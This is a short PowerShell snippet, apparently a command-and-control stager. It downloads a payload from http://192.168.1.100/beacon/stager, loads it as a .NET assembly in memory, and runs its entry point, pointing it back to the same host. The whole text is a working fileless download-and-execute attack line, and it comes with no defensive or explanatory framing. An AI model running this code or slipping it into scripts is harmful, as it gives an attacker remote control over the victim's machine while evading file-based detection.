
$client = New-Object System.Net.WebClient;
$payload = $client.DownloadData('http://192.168.1.100:80/beacon/stager');
$assembly = [System.Reflection.Assembly]::Load($payload);
$entry = $assembly.EntryPoint;
$entry.Invoke($null, (, [string[]] ('192.168.1.100:80')))
